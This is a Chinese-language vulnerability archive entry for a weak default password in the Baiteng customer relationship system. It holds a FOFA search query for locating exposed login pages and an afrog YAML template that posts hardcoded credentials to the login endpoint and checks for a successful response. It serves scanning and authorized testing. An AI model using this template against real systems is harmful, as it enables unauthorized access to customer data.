---
title: 'baiteng-customer-relationship-system-weak-password: 百腾客户关系系统弱口令'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 百腾客户关系系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/baiteng-customer-relationship-system-weak-password.yaml
biupoc_url: https://poc.biu.life/ti/7i7Uc5GIohIRL14s40WVnoQ0dZ9CkbKzbCiXzOBCWbHDhNJZcrUxwM4u3HSSaxD8hjYj6pmJBUGWtWDWzp1pBbnPVPCGNI5N7TSzdrB143oEykRUevbR-Oc4h9UYbbdfLgU5AVg-sgH8VoUV7w
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd
---

# baiteng-customer-relationship-system-weak-password: 百腾客户关系系统弱口令

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7i7Uc5GIohIRL14s40WVnoQ0dZ9CkbKzbCiXzOBCWbHDhNJZcrUxwM4u3HSSaxD8hjYj6pmJBUGWtWDWzp1pBbnPVPCGNI5N7TSzdrB143oEykRUevbR-Oc4h9UYbbdfLgU5AVg-sgH8VoUV7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：百腾客户关系系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

百腾客户关系系统弱口令fofa: body="百腾客户系统-登录"

## PoC

```yaml
id: baiteng-customer-relationship-system-weak-password

info:
  name: 百腾客户关系系统弱口令
  author: daffainfo
  severity: high
  verified: false
  description: |-
    百腾客户关系系统弱口令
    fofa: body="百腾客户系统-登录"
  tags: baiteeng,login,weakpassword
  created: 2024/06/18

set:
  hosturl: request.url
rules:
  r0:
    request:
      method: POST
      path: /Login/UserLogin
      headers:
        Origin: "{{hosturl}}"
        Referer: "{{hosturl}}"
        X-Requested-With: XMLHttpRequest
      body: |
        username=000011&password=0&referer=%24%7Bparam.referer%7D&mac=88%3A51%3AFB%3A47%3A08%3A75
    expression: response.status == 200 && response.body.bcontains(b'"status":200') && response.body.bcontains(b'"url":') && response.body.bcontains(b'"msg":') && response.headers["content-type"].contains("application/json")
expression: r0()
```

独立文件：[`pocs/2025/2025_baiteng-customer-relationship-system-weak-password-百腾客户关系系统弱口令.yaml`](../../pocs/2025/2025_baiteng-customer-relationship-system-weak-password-百腾客户关系系统弱口令.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/baiteng-customer-relationship-system-weak-password.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd
